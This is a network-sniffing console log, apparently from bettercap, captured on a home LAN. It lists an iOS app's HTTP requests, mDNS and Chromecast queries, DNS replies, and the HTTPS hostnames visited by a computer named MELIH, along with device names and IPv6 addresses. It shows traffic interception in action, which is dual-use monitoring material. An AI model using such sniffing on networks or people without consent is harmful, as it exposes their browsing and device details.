User-Agent: ExploreAnalog.system (unknown version) CFNetwork/1402 Darwin/22.2.0



192.168.1.0/24 > 192.168.1.11  » [13:35:33] [net.sniff.http.request] http 192 POST m.exploreanalog.com/a/r/main

POST /a/r/main HTTP/1.1
Host: m.exploreanalog.com
Content-Type: charset=utf-8
Content-Length: 478
Connection: close
User-Agent: ExploreAnalog.system (unknown version) CFNetwork/1402 Darwin/22.2.0



192.168.1.0/24 > 192.168.1.11  » [13:35:33] [net.sniff.http.request] http 192 POST m.exploreanalog.com/a/crep

POST /a/crep HTTP/1.1
Host: m.exploreanalog.com
Content-Type: charset=utf-8
Content-Length: 146
Connection: close
User-Agent: ExploreAnalog.system (unknown version) CFNetwork/1402 Darwin/22.2.0



192.168.1.0/24 > 192.168.1.11  » [13:35:33] [net.sniff.http.request] http 192 POST m.exploreanalog.com/a/crep

POST /a/crep HTTP/1.1
Host: m.exploreanalog.com
Content-Type: charset=utf-8
Content-Length: 146
Connection: close
User-Agent: ExploreAnalog.system (unknown version) CFNetwork/1402 Darwin/22.2.0



192.168.1.0/24 > 192.168.1.11  » [13:35:34] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:35:35] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:35:35] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » sn'[13:35:38] [endpoint.new] endpoint 192.168.1.6 detected as 32:48:3a:21:f9:49.
192.168.1.0/24 > 192.168.1.11  » sn[13:35:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » sn[13:35:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:40] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:40] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:40] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » net[13:35:42] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » net[13:35:42] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » net[13:35:43] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » net.sniff [13:35:52] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » net.sniff [13:35:52] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » net.sniff off
192.168.1.0/24 > 192.168.1.11  » net.sniff on
192.168.1.0/24 > 192.168.1.11  » [13:36:28] [net.sniff.http.request] http 192 POST m.exploreanalog.com/a/rep

POST /a/rep HTTP/1.1
Host: m.exploreanalog.com
Content-Type: charset=utf-8
Content-Length: 245
Connection: close
User-Agent: app_assistant (unknown version) CFNetwork/1402 Darwin/22.2.0



192.168.1.0/24 > 192.168.1.11  » [13:36:28] [net.sniff.http.request] http 192 POST m.exploreanalog.com/a/rep

POST /a/rep HTTP/1.1
Host: m.exploreanalog.com
Content-Type: charset=utf-8
Content-Length: 245
Connection: close
User-Agent: app_assistant (unknown version) CFNetwork/1402 Darwin/22.2.0



192.168.1.0/24 > 192.168.1.11  » [13:36:29] [net.sniff.http.request] http 192 POST m.exploreanalog.com/a/rep

POST /a/rep HTTP/1.1
Host: m.exploreanalog.com
Content-Type: charset=utf-8
Content-Length: 245
Connection: close
User-Agent: app_assistant (unknown version) CFNetwork/1402 Darwin/22.2.0



192.168.1.0/24 > 192.168.1.11  » [13:36:29] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:36:29] [net.sniff.http.request] http 192 POST m.exploreanalog.com/a/rep

POST /a/rep HTTP/1.1
Host: m.exploreanalog.com
Content-Type: charset=utf-8
Content-Length: 245
Connection: close
User-Agent: app_assistant (unknown version) CFNetwork/1402 Darwin/22.2.0



192.168.1.0/24 > 192.168.1.11  » [13:36:30] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:36:34] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:36:35] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:36:38] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:38] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:40] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:36:43] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:43] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:43] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
[13:36:43] [net.sniff.https] sni MELIH > https://config.edge.skype.com
192.168.1.0/24 > 192.168.1.11  » [13:36:43] [net.sniff.https] sni MELIH > https://config.edge.skype.com
192.168.1.0/24 > 192.168.1.11  » [13:36:43] [net.sniff.https] sni MELIH > https://ntp.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:43] [net.sniff.https] sni MELIH > https://ntp.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:43] [net.sniff.dns] dns gateway > MELIH : www.bingapis.com is 13.107.5.80
192.168.1.0/24 > 192.168.1.11  » [13:36:43] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:43] [net.sniff.dns] dns gateway > MELIH : www.bingapis.com is 13.107.5.80
192.168.1.0/24 > 192.168.1.11  » [13:36:43] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.dns] dns gateway > MELIH : edge.microsoft.com is 13.107.21.239, 204.79.197.239
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.dns] dns gateway > MELIH : edge.microsoft.com is 13.107.21.239, 204.79.197.239
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://edge.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://edge.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:44] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:45] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:45] [net.sniff.https] sni MELIH > https://www.bingapis.com
[13:36:45] [net.sniff.https] sni 192 > https://upgrader.live
192.168.1.0/24 > 192.168.1.11  » [13:36:45] [net.sniff.https] sni 192 > https://upgrader.live
192.168.1.0/24 > 192.168.1.11  » [13:36:45] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:45] [net.sniff.https] sni MELIH > https://www.bingapis.com
[13:36:45] [net.sniff.https] sni 192 > https://upgrader.live
192.168.1.0/24 > 192.168.1.11  » [13:36:45] [net.sniff.https] sni 192 > https://upgrader.live
192.168.1.0/24 > 192.168.1.11  » [13:36:45] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:45] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:45] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:45] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:45] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:45] [net.sniff.https] sni MELIH > https://www.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni 192 > https://upgrader.live
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni 192 > https://upgrader.live
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://edgeassetservice.azureedge.net
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://assets.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:46] [net.sniff.https] sni MELIH > https://edgeassetservice.azureedge.net
192.168.1.0/24 > 192.168.1.11  » [13:36:47] [net.sniff.dns] dns gateway > MELIH : sb.scorecardresearch.com is 13.32.121.37, 13.32.121.21, 13.32.121.17, 13.32.121.72
192.168.1.0/24 > 192.168.1.11  » [13:36:47] [net.sniff.dns] dns gateway > MELIH : sb.scorecardresearch.com is 13.32.121.37, 13.32.121.21, 13.32.121.17, 13.32.121.72
192.168.1.0/24 > 192.168.1.11  » [13:36:47] [net.sniff.https] sni MELIH > https://api.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:47] [net.sniff.https] sni MELIH > https://api.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:47] [net.sniff.https] sni MELIH > https://www.bing.com
192.168.1.0/24 > 192.168.1.11  » [13:36:47] [net.sniff.https] sni MELIH > https://www.bing.com
192.168.1.0/24 > 192.168.1.11  » [13:36:47] [net.sniff.https] sni MELIH > https://sb.scorecardresearch.com
192.168.1.0/24 > 192.168.1.11  » [13:36:47] [net.sniff.https] sni MELIH > https://sb.scorecardresearch.com
192.168.1.0/24 > 192.168.1.11  » [13:36:47] [net.sniff.https] sni MELIH > https://img-s-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:36:47] [net.sniff.https] sni MELIH > https://img-s-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:36:47] [net.sniff.https] sni MELIH > https://c.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:47] [net.sniff.https] sni MELIH > https://c.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:48] [net.sniff.https] sni MELIH > https://suggest.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:36:48] [net.sniff.https] sni MELIH > https://suggest.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:36:48] [net.sniff.https] sni MELIH > https://arc.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:48] [net.sniff.https] sni MELIH > https://arc.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:48] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:48] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:48] [net.sniff.https] sni MELIH > https://suggest.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:36:48] [net.sniff.https] sni MELIH > https://suggest.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:36:48] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:36:48] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:36:49] [net.sniff.https] sni MELIH > https://suggest.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:36:49] [net.sniff.https] sni MELIH > https://suggest.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:36:49] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
[13:36:49] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:49] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:49] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:49] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:49] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:50] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:50] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:50] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:50] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:50] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:50] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:50] [net.sniff.https] sni MELIH > https://srtb.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:50] [net.sniff.https] sni MELIH > https://srtb.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:51] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:36:51] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:36:51] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:51] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:51] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.mdns] mdns 192.168.1.6 : PTR query for _233637DE._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.mdns] mdns 192.168.1.6 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.dns] dns gateway > 192.168.1.6 : www.google.com is 216.239.38.120
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.dns] dns gateway > 192.168.1.6 : www.google.com is 216.239.38.120
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.mdns] mdns 192.168.1.6 : PTR query for _233637DE._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.mdns] mdns 192.168.1.6 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:36:52] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:36:53] [net.sniff.dns] dns gateway > 192.168.1.6 : www.google.com is 216.239.38.120
192.168.1.0/24 > 192.168.1.11  » [13:36:53] [net.sniff.dns] dns gateway > 192.168.1.6 : www.google.com is 216.239.38.120
192.168.1.0/24 > 192.168.1.11  » [13:36:53] [net.sniff.https] sni MELIH > https://r.msftstatic.com
192.168.1.0/24 > 192.168.1.11  » [13:36:53] [net.sniff.https] sni MELIH > https://r.msftstatic.com
192.168.1.0/24 > 192.168.1.11  » [13:36:53] [net.sniff.https] sni MELIH > https://r.msftstatic.com
192.168.1.0/24 > 192.168.1.11  » [13:36:53] [net.sniff.https] sni MELIH > https://r.msftstatic.com
192.168.1.0/24 > 192.168.1.11  » [13:36:53] [net.sniff.https] sni MELIH > https://ecn.dev.virtualearth.net
192.168.1.0/24 > 192.168.1.11  » [13:36:53] [net.sniff.https] sni MELIH > https://ecn.dev.virtualearth.net
192.168.1.0/24 > 192.168.1.11  » [13:36:53] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:36:54] [net.sniff.mdns] mdns 192.168.1.6 : PTR query for _233637DE._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:54] [net.sniff.mdns] mdns 192.168.1.6 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:36:54] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:36:54] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:36:54] [net.sniff.https] sni MELIH > https://www.bing.com
192.168.1.0/24 > 192.168.1.11  » [13:36:54] [net.sniff.https] sni MELIH > https://www.bing.com
192.168.1.0/24 > 192.168.1.11  » [13:36:54] [net.sniff.https] sni MELIH > https://img-s-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:36:54] [net.sniff.https] sni MELIH > https://img-s-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:36:54] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:54] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
[13:36:55] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
[13:36:55] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:55] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:55] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:55] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:55] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:55] [net.sniff.https] sni MELIH > https://prod-streaming-video-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:36:55] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:55] [net.sniff.https] sni MELIH > https://prod-streaming-video-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:36:55] [net.sniff.https] sni MELIH > https://prod-streaming-video-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:36:55] [net.sniff.https] sni MELIH > https://prod-streaming-video-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:36:56] [net.sniff.https] sni MELIH > https://suggest.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:36:56] [net.sniff.https] sni MELIH > https://suggest.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:36:56] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:56] [net.sniff.https] sni MELIH > https://img-s-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:36:56] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://img-s-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://images9.engageya.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://images9.engageya.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://images9.engageya.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://images9.engageya.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://images9.engageya.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://images9.engageya.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://images9.engageya.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://images9.engageya.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://images.archive-digger.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://images.archive-digger.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://images.archive-digger.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://images.archive-digger.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:57] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:36:59] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:37:00] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:37:04] [net.sniff.http.request] http MELIH GET unicorn.com/
192.168.1.0/24 > 192.168.1.11  » [13:37:04] [net.sniff.http.request] http MELIH GET unicorn.com/
192.168.1.0/24 > 192.168.1.11  » [13:37:04] [net.sniff.http.response] http 51.124.137.235:80 301 Moved Permanently -> MELIH (228 B text/html; charset=iso-8859-1)                                                                                                                                                       
192.168.1.0/24 > 192.168.1.11  » [13:37:04] [net.sniff.http.response] http 51.124.137.235:80 301 Moved Permanently -> MELIH (228 B text/html; charset=iso-8859-1)                                                                                                                                                       
192.168.1.0/24 > 192.168.1.11  » [13:37:04] [net.sniff.dns] dns gateway > MELIH : nav-edge.smartscreen.microsoft.com is 20.86.249.62
192.168.1.0/24 > 192.168.1.11  » [13:37:04] [net.sniff.dns] dns gateway > MELIH : nav-edge.smartscreen.microsoft.com is 20.86.249.62
192.168.1.0/24 > 192.168.1.11  » [13:37:04] [net.sniff.https] sni MELIH > https://unicorn.com
192.168.1.0/24 > 192.168.1.11  » [13:37:04] [net.sniff.https] sni MELIH > https://unicorn.com
192.168.1.0/24 > 192.168.1.11  » [13:37:04] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:37:04] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:37:04] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:37:04] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:37:04] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:37:05] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:37:07] [net.sniff.https] sni MELIH > https://cdn.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:07] [net.sniff.https] sni MELIH > https://cdn.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:07] [net.sniff.https] sni MELIH > https://cdn.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:07] [net.sniff.https] sni MELIH > https://cdn.plus4u.net
